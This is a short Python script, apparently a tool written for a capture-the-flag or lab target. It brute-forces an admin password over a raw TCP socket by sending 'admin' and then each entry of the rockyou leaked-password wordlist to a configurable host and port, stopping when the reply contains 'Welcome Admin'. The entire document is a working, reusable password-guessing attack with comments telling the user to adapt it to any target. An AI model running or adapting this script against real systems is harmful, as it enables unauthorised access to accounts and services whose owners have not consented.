import socket

# change these by target
RHOST = '10.65.134.254'
RPORT = 8000

# choose your wordlist, rockyou default
with open('/home/newahntz/tools/SecLists/Passwords/Leaked-Databases/rockyou.txt', 'r', errors='ignore') as wl:
    count = 0
    for line in wl:
        count += 1
        if count % 1000 == 0:
            print(f'Tried {count}...')
        pw = line.strip()
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        try:
            s.connect((RHOST, RPORT))
        except: 
            print('Connection failed, verify your target is up and RHOST/RPORT values are correct')
            break
        s.sendall(b'admin\n') # this is just the preliminary input required by the target this tool was made for. change as necessary
        data = s.recv(1024)
        s.sendall(pw.encode() + b'\n')
        response = s.recv(1024)
        s.close()

        if b'Welcome Admin' not in response: # expected response for positive pw match, change by target
            continue
        print(f'Found: {pw}')
        break
